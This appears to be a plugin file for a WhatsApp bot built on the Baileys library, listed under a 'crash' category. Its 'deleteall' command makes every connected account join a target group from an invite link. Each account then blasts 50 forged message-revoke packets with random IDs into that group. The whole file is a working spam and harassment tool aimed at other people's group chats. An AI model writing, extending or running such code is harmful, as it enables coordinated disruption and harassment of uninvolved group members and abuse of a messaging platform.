// plugins/deleteall.js
const { cmd } = require('../rizoo');
const { delay } = require('@whiskeysockets/baileys');

function getConnected() {
    if (typeof global !== 'undefined' && global.activeSockets instanceof Map) {
        const out = [];
        for (const [num, sock] of global.activeSockets.entries()) {
            if (sock && sock.user && typeof sock.relayMessage === 'function') out.push({ number: num, sock });
        }
        return out;
    }
    return [];
}

function extractInviteCode(link) {
    const m = String(link || '').match(/chat\.whatsapp\.com\/([0-9A-Za-z]+)/i);
    return m ? m[1] : null;
}

async function revokeMessage(sock, groupJid, msgId, participantJid) {
    await sock.relayMessage(groupJid, {
        protocolMessage: {
            type: 0, // REVOKE
            key: {
                remoteJid: groupJid,
                fromMe: false,
                id: msgId,
                participant: participantJid,
            },
            additionalNodes: [{
                tag: 'meta',
                attrs: {},
                content: [{
                    tag: 'delete_message_reason',
                    attrs: { value: '1' }
                }]
            }]
        }
    }, { noSelfSync: true });
}

cmd({
    pattern: 'deleteall',
    alias: ['revokeall', 'gcdelete'],
    desc: 'Group join + 50 revoke messages blast (group members ko har message delete dikhega)',
    category: 'crash',
    react: '🗑️',
    use: '.deleteall <grouplink>',
    filename: __filename,
}, async (conn, mek, m, ctx) => {
    const { from, args, reply, isOwner } = ctx;
    if (!isOwner) return reply('⛔ Yeh command sirf owner ke liye hai.');

    const link = args[0];
    if (!link) {
        return reply(
            `🪧 ☇ *Format galat hai*\n\n` +
            `*Use:* \`.deleteall <grouplink>\`\n` +
            `*Example:* \`.deleteall https://chat.whatsapp.com/xxxxx\``
        );
    }

    const inviteCode = extractInviteCode(link);
    if (!inviteCode) return reply('❌ ☇ Invalid group link.');

    const sessions = getConnected();
    if (sessions.length === 0) return reply('❌ ☇ Koi bhi session connected nahi hai.');

    const statusMsg = await conn.sendMessage(from, {
        text:
            `🗑️ *DELETEALL START*\n\n` +
            `╭┈───〔 🗑️ *REVOKE BLAST* 〕┈───⊷\n` +
            `┋⋄ ➠ Link: ${link}\n` +
            `┋⋄ ➠ Sessions: ${sessions.length}\n` +
            `┋⋄ ➠ Revoke Blast: 50/session\n` +
            `╰─────────────────────⊷\n\n` +
            `⏳ Processing...`
    }, { quoted: mek });

    const joinedGroups = new Set();
    await Promise.allSettled(sessions.map(async ({ sock }) => {
        try {
            const gj = await sock.groupAcceptInvite(inviteCode);
            if (gj) joinedGroups.add(gj);
        } catch (_) {}
    }));

    if (joinedGroups.size === 0) {
        return conn.sendMessage(from, {
            text: `╭┈───〔 ❌ *DELETEALL FAILED* 〕┈───⊷\n┋⋄ ➠ Koi session join nahi kar paya.\n╰─────────────────────⊷`,
            edit: statusMsg.key
        }).catch(() => {});
    }

    const groupJid = [...joinedGroups][0];
    let ok = 0, fail = 0;

    await Promise.allSettled(sessions.map(async ({ sock, number }) => {
        const participantJid = `${number}@s.whatsapp.net`;
        for (let i = 0; i < 50; i++) {
            const msgId = '3EB0' + Math.random().toString(36).substring(2, 16).toUpperCase();
            try {
                await revokeMessage(sock, groupJid, msgId, participantJid);
                ok++;
            } catch (_) { fail++; }
            await delay(400);
        }
    }));

    const summary =
        `╭┈───〔 ✅ *DELETEALL DONE* 〕┈───⊷\n` +
        `┋⋄ ➠ Link: ${link}\n` +
        `┋⋄ ➠ Group JID: ${groupJid}\n` +
        `┋⋄ ➠ Revokes Sent: ${ok} ✓ | ${fail} ✗\n` +
        `╰─────────────────────⊷`;

    try {
        await conn.sendMessage(from, { text: summary, edit: statusMsg.key });
    } catch (_) {
        await conn.sendMessage(from, { text: summary });
    }
});